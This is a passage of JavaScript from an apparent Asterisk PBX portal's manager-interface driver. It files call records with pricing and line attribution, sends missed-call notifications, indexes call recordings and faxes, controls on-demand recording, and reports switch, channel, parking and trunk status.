    // The switch's wall clock, moved to UTC: an AMI StartTime is written in the
    // Asterisk process's local zone, and stored as it arrived it put every call
    // hours out on a switch not set to UTC. See lib/switch-time.js. Read once,
    // so that the time that decides the price is the time on the record.
    const calldate = switchTimeToUtc(e.StartTime);
    const direction = ['inbound', 'outbound', 'internal'].includes(e.CallDirection)
      ? e.CallDirection
      : /^\d{7,}$/.test(e.Destination || '') && !(pricedAsRung(calldate) && holderOf(tenantId, e.Destination))
        ? 'outbound'
        : 'internal';
    // What the call history shows as the number called. On an inbound call
    // that is the DID the caller dialled, carried by the dialplan, because
    // Asterisk's own Destination is the last extension the channel reached --
    // "s" for anything that ends in a menu.
    //
    // And on a call that was refused, the number that was dialled: Destination
    // is then the name of the refusal, "intl" or "ceiling". See keepDialled.
    const refusal = REFUSED_AT.has(e.Destination);
    // A call taken back after it rang somebody has one more record, closed in
    // the moment between the two and so before the number could be put on it.
    // The record of the ring is already here and has it.
    const rang = () => db
      .prepare('SELECT dst FROM cdrs WHERE id > (SELECT MAX(id) FROM cdrs) - 500 AND tenant_id = ? AND uniqueid = ? AND dst <> ? ORDER BY id DESC')
      .get(tenantId, e.UniqueID || '', e.Destination)?.dst;
    const dst = ((direction === 'inbound' || refusal) && e.DialedNumber) || (refusal && rang()) || e.Destination || '';
    // Nobody was reached, whatever the record says. An account that plays a
    // notice before it records has its caller answered by the notice, so a call
    // refused a moment later was filed as answered -- and, now that it has its
    // number, would count towards the very limit that refused it.
    const wentNowhere = refusal && direction === 'outbound' && !e.DestinationChannel;
    const billsec = wentNowhere ? 0 : Number(e.BillableSeconds || 0);
    const r = deck
      ? // Rated on what was actually dialled out, never on the substitute
        // above: an inbound call is not a call to its own DID.
        rateCall({
          deckId: deck.id,
          dialed: e.Destination,
          billsec,
          direction,
          taxPct: taxPctFor(tenant),
          calldate,
        })
      : { millicentsPerMin: 0, costCents: 0, taxCents: 0 };
    /*
     * Whose call this was.
     *
     * Neither src nor dst answers that once a call leaves the building. On an
     * inbound PSTN call src is the outside caller and dst is the DID they
     * dialled; the extension that actually answered is named in no column --
     * it is on DestinationChannel, which this method has been reading and
     * throwing away while #indexRecording fifty lines below uses it to file
     * the recording against the right person. On outbound, the dialplan Sets
     * CALLERID(num) to the account's presented number before the call leaves,
     * so src is a DID as well. Only an internal call has the extension at
     * both ends, which is why a Recents tab filtered on src/dst showed those
     * and nothing else.
     *
     * resolveExtension is the recordings path's answer to the same question,
     * reused rather than reimplemented: destination channel first on an
     * inbound call, then the channel, then the dialled or calling number when
     * it is one of ours. Its no-fallback discipline is kept -- an
     * unattributable call gets an empty string and appears in nobody's
     * history, which is better than guessing it onto the wrong person's.
     */
    const line = resolveExtension({
      tenantId,
      direction,
      channel: e.Channel || '',
      destChannel: e.DestinationChannel || '',
      src: e.Source || '',
      dst,
    });

    // Somebody who rang in and was sent on to an outside number: the far end
    // of the record is this account's own trunk. The account pays for that
    // leg, and until it was written down nothing counted it.
    const trunk = direction !== 'outbound' && billsec > 0 && String(e.DestinationChannel || '').startsWith('PJSIP/trunk-') ? outboundTrunkFor(tenantId) : null;
    // Seven digits stay as they are: a + would make 555 1234 a number in Brazil.
    const sentOut = trunk && String(e.DestinationChannel).startsWith(`PJSIP/${trunkId(trunk)}-`) && countsAsOutside(e.Destination)
      ? /^\d{7}$/.test(e.Destination) ? e.Destination : outsideE164(e.Destination).slice(0, 40)
      : '';

    const info = db
      .prepare(
        `INSERT INTO cdrs (tenant_id, uniqueid, calldate, clid, src, dst, direction, channel,
                           disposition, duration, billsec, rate_millicents, cost_cents, tax_cents,
                           line_extension, cdr_key, sent_out, sent_out_cents, linkedid)
         VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
         ON CONFLICT DO NOTHING`,
      )
      .run(
        tenantId,
        e.UniqueID || e.Uniqueid || '',
        calldate,
        e.CallerID || '',
        e.Source || '',
        dst,
        direction,
        e.Channel || '',
        wentNowhere ? 'FAILED' : e.Disposition || 'ANSWERED',
        Number(e.Duration || 0),
        billsec,
        r.millicentsPerMin,
        r.costCents,
        r.taxCents,
        line?.number ? String(line.number) : '',
        key,
        sentOut,
        sentOut && deck ? rateCall({ deckId: deck.id, dialed: sentOut, billsec, direction: 'outbound', calldate }).costCents : 0,
        // Empty on a record read back from the file, of a call nobody here heard.
        this.watch.linkedidOf(e.UniqueID || e.Uniqueid || ''),
      );
    // Filed by somebody else in the instant between the check and the write
    // (another node on the same database): theirs stands, and nothing below
    // runs a second time for it.
    if (!info.changes) return 'duplicate';

    this.#indexRecording(e, { tenantId, cdrId: Number(info.lastInsertRowid), direction, billsec });
    // A conversation with an AI receptionist is minutes the platform pays its
    // provider for. The agent's own leg says how long it was (ai-usage.js);
    // this is for a switch whose dialplan is from before it could.
    if (billsec > 0 && String(e.DestinationChannel || '').startsWith(`PJSIP/${AI_ENDPOINT}-`)) {
      try {
        chargeFromRecord({
          tenantId,
          cdrId: info.lastInsertRowid,
          callId: e.UniqueID || e.Uniqueid || '',
          channel: e.DestinationChannel,
          answered: (e.Disposition || 'ANSWERED') === 'ANSWERED',
          seconds: billsec,
          at: calldate,
        });
      } catch (err) {
        console.error(`[ai] a receptionist conversation could not be recorded: ${err.message}`);
      }
    }
    this.#indexFax(e, { tenantId });
    // A record read back is days old as often as not, and a missed-call push
    // for it would be news about nothing. One that ended in the last couple of
    // minutes is the exception: it can be read back an instant before its live
    // event arrives, which then finds it filed and says nothing -- so it is
    // told about here instead.
    if (!backfill || recentlyEnded(e)) this.#tellAboutMissed(e, { tenantId, direction, line });
    // An international or premium call adds to the account's day: alert at
    // the threshold, and block where blocking is on (services/toll-guard.js).
    // Fired and forgotten; it never throws.
    if (direction === 'outbound' && billsec > 0 && tollKind(e.Destination)) scheduleTollCheck(tenantId);
    // And any outside call to the account's whole day (services/spend-guard.js).
    if (billsec > 0 && (sentOut || (direction === 'outbound' && countsAsOutside(e.Destination)))) scheduleTotalCheck(tenantId);
    return 'filed';
  }

  /** The receptionist conversations the switch noted while nobody was listening. Never rejects. */
  async #aiLegs() {
    if (!this.connected) return;
    try {
      await collectAiLegs(this);
    } catch (err) {
      console.warn(`[ai] could not read the switch's notes of receptionist conversations: ${err.message}`);
    }
  }

  /** Those notes: [{ key, value }]. None is an ordinary answer, which the switch words as an error. */
  async aiLegs() {
    const res = await this.client.action({ Action: 'DBGetTree', Family: LEG_FAMILY });
    return (res.rows ?? []).flatMap((row) => {
      const key = String(row.Key ?? '').replace(new RegExp(`^/?${LEG_FAMILY}/`), '');
      return key ? [{ key, value: String(row.Val ?? '') }] : [];
    });
  }

  async forgetAiLeg(key) {
    if (/^[A-Za-z0-9._-]+$/.test(String(key))) await this.client.action({ Action: 'DBDel', Family: LEG_FAMILY, Key: String(key) });
  }

  /**
   * Reads the switch's local copy of its call records and files what is
   * missing. Single-flight: asked again while it runs (a reconnect during a
   * long read), it runs once more afterwards, so a record written meanwhile
   * is not left for the next outage.
   */
  async #reconcile() {
    if (this.reconciling) {
      this.reconcileAgain = true;
      return;
    }
    this.reconciling = true;
    try {
      do {
        this.reconcileAgain = false;
        const r = await reconcileCdrs({ store: (e) => this.#storeCdr(e, { backfill: true }) });
        this.lastBackfill = r;
        if (r.filed) {
          console.log(
            `[asterisk] filed ${r.filed} call record(s) that ended while the portal was not listening (from ${r.file})`,
          );
        }
        // Said once per reason. No file is the ordinary state of a switch on
        // another host, or one not yet updated, and is not worth a line on
        // every reconnect.
        if (r.error && r.error !== this.lastBackfillError) {
          console.warn(`[asterisk] call records were not read back from the switch's file: ${r.error}`);
        }
        this.lastBackfillError = r.error;
        // Asked every time, found something or not: a late notice the mail
        // server refused last time is owed another try.
        this.#lateEmergenciesSoon();
      } while (this.reconcileAgain);
    } catch (err) {
      console.warn(`[asterisk] reading back call records failed: ${err.message}`);
    } finally {
      this.reconciling = false;
    }
  }

  /**
   * Lists the 911 calls nobody was told about, two seconds from now.
   *
   * Not at once: one call is several records, one for each road it was
   * offered to, and a live call's announcement may still be on its way
   * through the same connection.
   */
  #lateEmergenciesSoon() {
    clearTimeout(this.lateEmergencyTimer);
    this.lateEmergencyTimer = setTimeout(() => recordLateEmergencies(), 2000);
    this.lateEmergencyTimer.unref?.();
  }

  /** The display name out of a CDR's `"Name" <number>`, or nothing. */
  #nameFromClid = (clid) => {
    const quoted = /^"([^"]*)"/.exec(String(clid ?? '').trim());
    const name = (quoted?.[1] ?? '').trim();
    // Asterisk writes the number into the name slot when the carrier sent no
    // name, and a row reading "12125551234 called" twice over says less than
    // one that just gives the number.
    return /^[\d+\s()-]*$/.test(name) ? '' : name;
  };

  /*
   * A call somebody did not get.
   *
   * The other half of "notifications should arrive when the app is closed".
   * An incoming call already wakes the handset before it is dialled -- see
   * renderMobileWake -- but that wake is about a phone that is ringing now,
   * and it is deliberately given thirty seconds to live. Nothing followed it
   * to say the call went unanswered, so a closed app showed no missed-call
   * badge until somebody opened it and the Recents tab was fetched.
   *
   * Only inbound, and only where the line is known: an outbound call that got
   * a busy tone is not something to chase, and a call this switch could not
   * attribute belongs to nobody. Both of those are the same judgements the
   * app already makes when it renders the list.
   *
   * And only when nobody took the call, once for a line. One record is one
   * phone that was rung, not one call: told from those alone, somebody who
   * picked up at their desk had a missed call on their mobile, and everybody
   * in a ring group was told of every call a colleague answered. Whether
   * somebody did is what call-watch heard. This is for a call it did not hear
   * from the start -- the portal was restarting, or lost the switch for a
   * moment -- where the records have to say it between them.
   */
  #tellAboutMissed(e, { tenantId, direction, line }) {
    if (direction !== 'inbound') return;
    if (!line?.id) return;
    if ((e.Disposition || 'ANSWERED') === 'ANSWERED') return;
    const uniqueid = e.UniqueID || e.Uniqueid || '';
    if (this.watch.heard(uniqueid)) return;

    const once = `${tenantId}|${uniqueid}|${line.id}`;
    if (this.askingRecords.has(once)) return;
    this.askingRecords.add(once);
    // The records of one call arrive one after another, and the one that says
    // it was answered is as likely as not behind this one.
    setTimeout(() => {
      this.askingRecords.delete(once);
      try {
        if (this.#answeredByRecords({ tenantId, uniqueid, since: e })) return;
      } catch (err) {
        console.warn(`[push] could not look up whether a call was answered: ${err.message}`);
        return;
      }
      pushMissed({
        tenantId,
        lineId: line.id,
        fromNumber: String(e.Source || ''),
        // Out of the CDR's `"Name" <number>`, not e911's callerName -- that
        // one names a *location's* contact and takes an address.
        fromName: this.#nameFromClid(e.CallerID || ''),
        at: switchTimeToUtc(e.StartTime),
      });
    }, RECORDS_SETTLE_MS).unref?.();
  }

  /**
   * Whether the call records say somebody took this call after the phone in
   * `since` was rung. A record's key ends with the phone it reached; one that
   * reached none is the menu or the voicemail answering, and the AI
   * receptionist is a robot.
   */
  #answeredByRecords({ tenantId, uniqueid, since }) {
    return db
      .prepare("SELECT cdr_key FROM cdrs WHERE tenant_id = ? AND uniqueid = ? AND disposition = 'ANSWERED' AND calldate >= datetime(?, '-1 day')")
      .all(tenantId, uniqueid, switchTimeToUtc(since.StartTime))
      .some(({ cdr_key }) => {
        const [, , ended = '', reached = ''] = cdr_key.split('|');
        return reached && !reached.startsWith(`PJSIP/${AI_ENDPOINT}-`) && ended >= String(since.EndTime || '').trim();
      });
  }

  /**
   * Indexes the recordings this call produced, if it produced any.
   *
   * The dialplan puts the paths on the CDR user field, because the portal
   * cannot reconstruct a filename afterwards -- it contains the channel's own
   * uniqueid and the second the recording started. Two kinds, comma
   * separated, and a call can carry one of each:
   *
   *   rec:<path>  -- the account's policy recorded this call
   *   otr:<path>  -- somebody *may* have started a recording part-way through,
   *                  by feature code or from the portal. The dialplan names
   *                  the file up front and has no way to know whether the key
   *                  was ever pressed, so the file existing on disk is the
   *                  answer. That is why this one is skipped when it is not
   *                  there, rather than filed as missing audio.
   *   otrby:<id>   -- the portal user who pressed the button, when it was
   *                  pressed there. A feature code on a handset carries no
   *                  such thing, and the id rather than the address because a
   *                  CDR user field is not long enough to spend on an email.
   *
   * After a semicolon comes what is written on the other channel of the call:
   * the switch puts the two together. A recording started from the portal on
   * the phone that was called is only there. A rec: is not taken from it: that
   * channel has a record of its own, which says whose recording it is.
   *
   * The paths are treated as untrusted even though we generated them: they
   * have been through a config file and a PBX, and resolveFile() in the store
   * is what stops a doctored one reading outside the recordings directory.
   */
  #indexRecording(e, { tenantId, cdrId, direction, billsec }) {
    const [own, ...others] = String(e.UserField || '').split(';').map((side) => side.split(',').map((t) => t.trim()));
    const fields = [...own, ...others.flat().filter((t) => !t.startsWith('rec:'))];
    const tokens = [...new Set(fields.filter((t) => /^(rec|otr):/.test(t)))];
    if (!tokens.length) return;

    const byId = Number(fields.find((t) => /^otrby:\d+$/.test(t))?.slice(6));
    const startedBy = byId
      ? (db.prepare('SELECT email FROM users WHERE id = ?').get(byId)?.email ?? '')
      : '';

    const extension = resolveExtension({
      tenantId,
      direction,
      channel: e.Channel,
      destChannel: e.DestinationChannel,
      src: e.Source,
      dst: e.Destination,
    });

    for (const token of tokens) {
      const onDemand = token.startsWith('otr:');
      const relative = token.slice(4).trim();
      if (!relative) continue;
      // Named up front, written only if somebody pressed the key.
      if (onDemand && !fileExists(relative)) continue;

      try {
        // How long the file is, for the place of any silence in it: read before
        // it is filed, which is when it may be encrypted.
        pausesMeasured({ tenantId, path: relative, seconds: wavSeconds(relative) });
        record({
          tenantId,
          cdrId,
          extension,
          uniqueid: e.UniqueID || e.Uniqueid || '',
          direction,
          src: e.Source || '',
          dst: e.Destination || '',
          startedAt: switchTimeToUtc(e.StartTime),
          // The billed seconds are the whole call. A one-touch recording
          // covers part of it, and the file is the only thing that knows how
          // much -- so it is measured rather than assumed.
          duration: onDemand ? wavSeconds(relative) ?? billsec : billsec,
          relativePath: relative,
          triggerType: onDemand ? 'on_demand' : 'automatic',
          // A feature code on a handset does not say who pressed it, and
          // saying so is better than leaving the field blank as though the
          // policy had made this recording.
          startedBy: onDemand ? startedBy || 'handset' : '',
          consent: onDemand ? ON_DEMAND_CONSENT : null,
        });
      } catch (err) {
        // A recording that exists on disk and not in the database is invisible
        // to retention and to the people entitled to it, so this is loud.
        console.error(`[asterisk] could not index recording ${relative}: ${err.message}`);
      }
    }
  }

  /**
   * Files a fax the switch received.
   *
   * The dialplan puts `fax:<absolute path>` on the CDR user field when
   * ReceiveFax runs, the same way a recording carries `rec:`. Absolute
   * because the dialplan builds it that way; stored relative, so the tree can
   * move without rewriting every row.
   */
  #indexFax(e, { tenantId }) {
    const token = String(e.UserField || '')
      .split(',')
      .map((t) => t.trim())
      .find((t) => t.startsWith('fax:'));
    if (!token) return;

    const absolute = token.slice(4).trim();
    if (!absolute) return;
    const relative = path.relative(faxRoot(), absolute);

    try {
      const line = db
        .prepare(
          `SELECT f.id FROM fax_lines f JOIN dids d ON d.id = f.did_id
            WHERE f.tenant_id = ? AND d.e164 = ?`,
        )
        .get(tenantId, e.Destination || '');
      recordInbound({
        tenantId,
        relativePath: relative,
        from: e.Source || '',
        to: e.Destination || '',
        faxLineId: line?.id ?? null,
        receivedAt: switchTimeToUtc(e.StartTime),
      });
    } catch (err) {
      // A fax on disk that nothing has indexed is a fax nobody can find, so
      // this is loud rather than swallowed.
      console.error(`[fax] could not index ${absolute}: ${err.message}`);
    }
  }

  /**
   * Starts recording a call already in progress, from the portal.
   *
   * The path goes onto the CDR user field first, so the recording is indexed
   * by the same route as every other one when the call ends. Doing it the
   * other way round would leave a window where the audio exists and nothing
   * knows to expire it.
   */
  async recordChannel({ uniqueid, channel, file, format = 'wav', startedByUserId = null }) {
    // Asked of the switch rather than of anything this process remembers: a
    // feature code pressed on a handset never reaches the portal. And of the
    // whole call, not this end of it: the recording may be running on the other.
    if ((await this.recordingsOn({ channel })).length) {
      return { success: false, message: 'This call is already being recorded' };
    }

    const existing = await this.client.action({
      Action: 'Getvar',
      Channel: channel,
      Variable: 'CDR(userfield)',
    });
    const current = String(existing.Value ?? '').replace(/^\(null\)$/, '');
    const marker = `otr:${file}.${format}`;
    if (!current.includes(marker)) {
      // Replaces any otr: the dialplan pre-named for the feature code: the
      // recording is the one starting now, and two names for one file would
      // leave a row pointing at nothing.
      const kept = current
        .split(',')
        .map((t) => t.trim())
        .filter((t) => t && !/^otr(by)?:/.test(t));
      const next = [...kept, marker, startedByUserId ? `otrby:${Number(startedByUserId)}` : '']
        .filter(Boolean)
        .join(',');
      await this.client.action({
        Action: 'Setvar',
        Channel: channel,
        Variable: 'CDR(userfield)',
        Value: next,
      });
    }

    const res = await this.client.action({
      Action: 'MixMonitor',
      Channel: channel,
      File: `${storageRoot()}/${file}.${format}`,
      // b -- only the bridged audio, matching what the dialplan records.
      Options: 'b',
    });
    const success = /success/i.test(res.Response || '');
    if (success) {
      const live = this.live.get(uniqueid);
      if (live) {
        live.recording = true;
        // A new recording starts unpaused, whatever the last one was.
        live.recording_paused = false;
      }
    }
    return { success, message: res.Message };
  }

  /**
   * Every recording of the conversation this channel is in, each as
   * { uniqueid, channel, path } of the channel it runs on.
   *
   * Seldom the phone asked about. The account's own recording is on the
   * channel that ran the dialplan, the caller's on a call that came in, and a
   * phone app beside a desk phone is reached through a pair of channels of the
   * switch's own: so whoever is at the other end is asked, and at the other end
   * of that, until there is nobody new. And there can be more than one: two
   * recorded calls joined by a transfer go on into a file each.
   */
  async recordingsOn({ channel }) {
    const ask = async (ch, v) => String((await this.client.action({ Action: 'Getvar', Channel: ch, Variable: v })).Value ?? '').replace(/^\(null\)$/, '');
    const found = [];
    const seen = new Set();
    // A set is walked in the order it is filled, what is added on the way included.
    const everybody = new Set([channel]);
    for (const ch of everybody) {
      if (!ch || seen.has(ch)) continue;
      seen.add(ch);
      const file = await ask(ch, 'MIXMONITOR_FILENAME');
      if (file) found.push({ channel: ch, uniqueid: await ask(ch, 'UNIQUEID'), path: path.relative(storageRoot(), file) });
      const half = /^(Local\/.+;)([12])$/.exec(ch);
      if (half) everybody.add(`${half[1]}${half[2] === '1' ? 2 : 1}`);
      for (const other of (await ask(ch, 'BRIDGEPEER')).split(',')) everybody.add(other);
    }
    return found;
  }

  /** Tells the phone that pressed the pause key what became of it (renderPauseKey). */
  async setRecordingKeyResult(id, verdict) {
    const key = String(id).replace(/[^A-Za-z0-9._-]/g, '');
    const res = await this.client.action(
      verdict
        ? { Action: 'DBPut', Family: 'recpause', Key: key, Val: String(verdict).replace(/[^a-z]/g, '') }
        : { Action: 'DBDel', Family: 'recpause', Key: key },
    );
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  /**
   * Pauses or resumes whatever is being recorded on this one channel, which
   * recordingsOn() has named -- the account's own policy or one started part-way. MixMonitorMute writes
   * silence for the paused stretch rather than cutting it out, so the file
   * still runs the length of the call and shows plainly where the gap was.
   */
  async pauseRecordChannel({ uniqueid, channel, paused }) {
    const res = await this.client.action({ Action: 'MixMonitorMute', Channel: channel, Direction: 'both', State: paused ? '1' : '0' });
    const success = /success/i.test(res.Response || '');
    if (success) {
      const live = this.live.get(uniqueid);
      if (live) live.recording_paused = Boolean(paused);
    }
    return { success, message: res.Message };
  }

  /** The channel with this id, while it is up. */
  async channelOf(uniqueid) {
    return this.live.get(uniqueid)?.channel ?? null;
  }

  async stopRecordChannel({ uniqueid, channel }) {
    const res = await this.client.action({ Action: 'StopMixMonitor', Channel: channel });
    const success = /success/i.test(res.Response || '');
    if (success) {
      const live = this.live.get(uniqueid);
      if (live) {
        live.recording = false;
        live.recording_paused = false;
      }
    }
    return { success, message: res.Message };
  }

  /**
   * What the switch says about itself: version, and two settings the portal
   * depends on and cannot see any other way.
   *
   * Cached, because none of it changes without a restart -- and a restart
   * drops the AMI connection, which clears the cache on reconnect.
   *
   * A failure here is not a failure of status(). A manager account without
   * the authority for CoreSettings still gives perfectly good live calls, so
   * a denial costs the version line and nothing else.
   *
   * The permission is on the *write* line, which reads like a mistake and is
   * not: AMI checks actions against write= and uses read= only to decide
   * which events an account receives. Verified against Asterisk 20.6 --
   * read=system,reporting with write=call is refused, and read=call with
   * write=system,reporting is allowed.
   */
  async #settings() {
    if (this.coreSettings) return this.coreSettings;
    const yes = (v) => (v == null ? null : /^(yes|true|1)$/i.test(String(v).trim()));
    try {
      const s = await this.client.action({ Action: 'CoreSettings' });
      if (!/success/i.test(s.Response || '')) throw new Error(s.Message || 'refused');
      this.coreSettings = {
        version: s.AsteriskVersion || null,
        ami_version: s.AMIversion || null,
        system_name: s.SystemName || null,
        cdr_enabled: yes(s.CoreCDRenabled),
        realtime_enabled: yes(s.CoreRealTimeEnabled),
      };
    } catch (err) {
      // Not cached: a permission that gets granted should take effect on the
      // next look, without restarting the portal.
      return {
        version: null,
        ami_version: null,
        system_name: null,
        cdr_enabled: null,
        realtime_enabled: null,
        // Said rather than swallowed. "Unknown" with no reason is what sent
        // somebody looking at the switch in the first place.
        error:
          `Version unavailable: CoreSettings was refused (${err.message}). Add "system" or ` +
          '"reporting" to the write= line of the manager account in manager.conf, then: ' +
          'asterisk -rx "manager reload"',
      };
    }
    return this.coreSettings;
  }

  async status() {
    if (!this.client.connected) {
      // The reason travels with the status. A dashboard that says "not
      // connected" and nothing else sends somebody reading logs to find out
      // what this process already knows.
      return {
        driver: 'ami',
        connected: false,
        active_channels: 0,
        active_calls: 0,
        endpoint: this.where,
        error: this.lastError,
      };
    }
    const core = await this.client.action({ Action: 'CoreStatus' });
    // The version comes from CoreSettings, not CoreStatus.
    //
    // CoreStatus returns when the switch started, when it last reloaded and
    // how many calls are up -- and nothing else. Asking it for AsteriskVersion
    // is asking for a field it has never returned, so the portal read
    // "unknown" on a perfectly healthy switch, which looks exactly like a
    // switch that could not be reached.
    const settings = await this.#settings();
    const chans = await this.client.action({ Action: 'CoreShowChannels' });
    const channels = (chans.rows || []).filter((r) => r.Event === 'CoreShowChannel');
    return {
      driver: 'ami',
      connected: true,
      endpoint: this.where,
      version: settings.version,
      // The same thing without a distribution's packaging suffix, for the
      // places that have a line rather than a card.
      version_short: shortVersion(settings.version),
      // Why it is not known, when it is not. "Unknown" on its own is what
      // sends somebody to look at a switch that is working fine.
      version_error: settings.error ?? null,
      ami_version: settings.ami_version,
      // What the switch itself says about two things the portal depends on
      // and cannot otherwise see: whether CDRs are being written at all, and
      // whether it is reading configuration from a database.
      cdr_enabled: settings.cdr_enabled,
      realtime_enabled: settings.realtime_enabled,
      system_name: settings.system_name,
      uptime_seconds: uptimeFrom(core.CoreStartupDate, core.CoreStartupTime),
      started: core.CoreStartupTime ? `${core.CoreStartupDate} ${core.CoreStartupTime}` : null,
      reloaded: core.CoreReloadTime ? `${core.CoreReloadDate} ${core.CoreReloadTime}` : null,
      active_channels: channels.length || this.live.size,
      active_calls: Math.ceil((channels.length || this.live.size) / 2),
      // Whether call records are actually arriving.
      //
      // The Cdr event only exists if cdr_manager.so is loaded and enabled,
      // which is a separate config file nothing forces you to write. Miss it
      // and AMI connects, live calls work, every screen looks healthy -- and
      // no call is ever written to history or to an invoice. A connection is
      // not the same as a feed, so the two are reported separately.
      cdr: {
        received: this.cdrsSeen,
        unattributed: this.cdrsUnattributed,
        last_at: this.lastCdrAt,
        // The last read-back of the switch's local copy: how many records it
        // found that had been missed, and why it could not read, if it could not.
        backfill: this.lastBackfill ?? null,
      },
      contacts_known: this.contacts.size,
      primed_at: this.primedAt,
    };
  }

  /**
   * The bridges that only keep channels waiting. The channel list gives a
   * bridge's id and not its sort. With no answer, being in one bridge counts as
   * being on one call, which can only refuse to end more.
   */
  async #holdingBridges() {
    const res = await this.client.action({ Action: 'BridgeList' }, { timeout: ASK_MS }).catch(() => ({}));
    return new Set((res.rows || []).filter(holds).map((b) => b.BridgeUniqueid));
  }

  /**
   * Asks the switch what number a carrier's leg was dialled at, for those the
   * portal did not hear dialled: it has restarted, or lost the switch, since.
   * One it does not say stays unexplained, and is not ended. Where there are
   * more than are asked about at once, the next list asks about the rest.
   */
  async #askNumbers(legs) {
    const unknown = [];
    for (const leg of unexplainedLegs(legs, this.legs)) {
      leg.called = this.live.get(leg.uniqueid)?.called;
      if (leg.called === undefined) unknown.push(leg);
    }
    await Promise.all(unknown.slice(0, LEGS_ASKED).map(async (leg) => {
      const res = await this.client.action({ Action: 'Getvar', Channel: leg.channel, Variable: 'CHANNEL(pjsip,remote_uri)' }, { timeout: ASK_MS }).catch(() => ({}));
      leg.called = /^<?sips?:([^@;>]+)@/i.exec(res.Value ?? '')?.[1];
      // Kept with the call, and gone with it.
      const live = this.live.get(leg.uniqueid);
      if (live && leg.called) live.called = leg.called;
    }));
  }

  async listChannels(tenantIds = null) {
    const res = await this.client.action({ Action: 'CoreShowChannels' });
    const holding = (res.rows || []).some((r) => r.BridgeId) ? await this.#holdingBridges() : new Set();
    const seconds = (r) => Number(r.Duration?.split(':').reduce((a, b) => a * 60 + Number(b), 0) || 0);
    // Judged over the whole switch and before anything is left out: the
    // carrier's leg of a call can belong to no account.
    const legs = (res.rows || []).map((r) => ({
      uniqueid: r.Uniqueid, linkedid: r.Linkedid, bridge: holding.has(r.BridgeId) ? '' : r.BridgeId, channel: r.Channel, context: r.Context, exten: r.Exten,
      priority: r.Priority, application: r.Application, data: r.ApplicationData, duration: seconds(r),
      tenant_id: tenantIdFromAccount(r.AccountCode) || tenantIdFromContext(r.Context),
    }));
    await this.#askNumbers(legs).catch((err) => console.error(`[asterisk] could not ask what calls were dialled at: ${err.message}`));
    const pausedNow = pausedCalls(legs, this.recordings);
    const rows = withEndRefused((res.rows || []).map((r) => ({
      uniqueid: r.Uniqueid,
      tenant_id: tenantIdFromContext(r.Context),
      channel: r.Channel,
      caller: r.CallerIDNum,
      connected: r.ConnectedLineNum || r.Exten,
      state: r.ChannelStateDesc,
      duration: seconds(r),
      direction: 'unknown',
      // What this portal started, which is not the same as what is recording.
      // A feature code pressed on a handset does not come through AMI, so null
      // means "not known here" rather than "not recording" -- the start action
      // asks the channel itself before doing anything.
      recording: this.live.get(r.Uniqueid)?.recording ?? null,
      // Paused by the button or the key, on whichever leg of the call that
      // was; null when it never was, and only while recording.
      recording_paused: pausedNow.get(r.Linkedid) ?? (this.live.get(r.Uniqueid)?.recording === false ? false : (this.live.get(r.Uniqueid)?.recording_paused ?? null)),
    })), legs, this.legs);
    if (!tenantIds) return rows;
    const set = new Set(tenantIds);
    return rows.filter((r) => set.has(r.tenant_id));
  }

  async endRefusedOn(endpoint) {
    return endRefusedOn(await this.listChannels(), endpoint);
  }

  /**
   * Who is sitting in a parking slot right now.
   *
   * A parked call is on no channel anybody is talking to, so it does not
   * appear in CoreShowChannels the way a live call does -- which is why the
   * Live calls page could show an empty switch while three callers waited in
   * an orbit. This is the other half of that page.
   *
   * The account comes from the lot name rather than from the channel: the
   * parkee's context is whatever context it was parked from, but the lot is
   * `t<tenant>-park-<id>` by construction, so it is the one field that
   * cannot be ambiguous about whose call this is.
   */
  async listParkedCalls(tenantIds = null) {
    const res = await this.client.action({ Action: 'ParkedCalls' }).catch(() => ({ rows: [] }));
    const rows = (res.rows || [])
      .filter((r) => r.Event === 'ParkedCall')
      .map((r) => {
        // Asterisk spells this header `Parkinglot`, with a small L, in the
        // event -- and `ParkingLot` in the action that asks for it. Reading
        // the wrong one gets undefined, and undefined here means every parked
        // call is attributed to nobody and shown to no one.
        const lot = String(r.Parkinglot ?? r.ParkingLot ?? '');
        const owner = /^t(\d+)-park-\d+$/.exec(lot);
        return {
          lot,
          tenant_id: owner ? Number(owner[1]) : null,
          slot: String(r.ParkingSpace ?? ''),
          channel: r.ParkeeChannel ?? '',
          uniqueid: r.ParkeeUniqueid ?? '',
          caller: cid(r.ParkeeCallerIDNum),
          caller_name: cid(r.ParkeeCallerIDName),
          /*
           * The other half of the parkee's identity, carried rather than
           * dropped.
           *
           * A channel's caller id is who is *on* it and its connected line is
           * who it is talking to, and which of those is the person in the slot
           * depends on how the call arrived. An inbound call parks the trunk
           * channel, whose caller id is the customer -- right. An outbound
           * call parks the channel we dialled out on, whose caller id is the
           * number *we* presented and whose connected line is the person we
           * rang -- so reading only the caller id there labels the slot with
           * our own DID.
           *
           * Both are reported and lib/parking.js decides, because it is the
           * half that knows which numbers belong to the account.
           */
          connected: cid(r.ParkeeConnectedLineNum),
          connected_name: cid(r.ParkeeConnectedLineName),
          // Who put it there, so a call that times out and comes back to a
          // phone nobody is at can be explained.
          parked_by: r.ParkerDialString ?? '',
          // Both, because one without the other says nothing: 40 seconds in
          // is only alarming if it comes back at 45.
          duration: Number(r.ParkingDuration ?? 0),
          timeout: Number(r.ParkingTimeout ?? 0),
        };
      });
    if (!tenantIds) return rows;
    const set = new Set(tenantIds);
    return rows.filter((r) => set.has(r.tenant_id));
  }

  /**
   * What the carrier trunks are actually doing, asked of the switch.
   *
   * `trunks.status` is a stored column that defaults to 'registered', so it
   * says a trunk is up from the moment somebody adds one and keeps saying it
   * whatever happens afterwards. Registration state is not a property of a
   * row -- it changes without anybody touching the portal, which is the whole
   * reason it needs watching.
   *
   * PJSIPShowRegistrationsOutbound reports the REGISTER the switch is
   * sending. A trunk with no registration is not broken -- an
   * IP-authenticated carrier wants none -- so those are reported by whether
   * the carrier is answering qualify instead.
   */
  async listTrunks() {
    const trunks = db.prepare('SELECT * FROM trunks ORDER BY id').all();
    if (!trunks.length) return [];

    const regs = await this.client
      .action({ Action: 'PJSIPShowRegistrationsOutbound' })
      .catch(() => ({ rows: [] }));
    const byName = new Map(
      (regs.rows || [])
        .filter((r) => r.Event === 'OutboundRegistrationDetail')
        .map((r) => [String(r.ObjectName), r]),
    );

    // Contacts tell us whether the far end is answering at all, which is the
    // only signal available for a trunk that does not register.
    const contacts = await this.client
      .action({ Action: 'PJSIPShowContacts' })
      .catch(() => ({ rows: [] }));
    const aorStatus = new Map(
      (contacts.rows || [])
        .filter((r) => r.Event === 'ContactList')
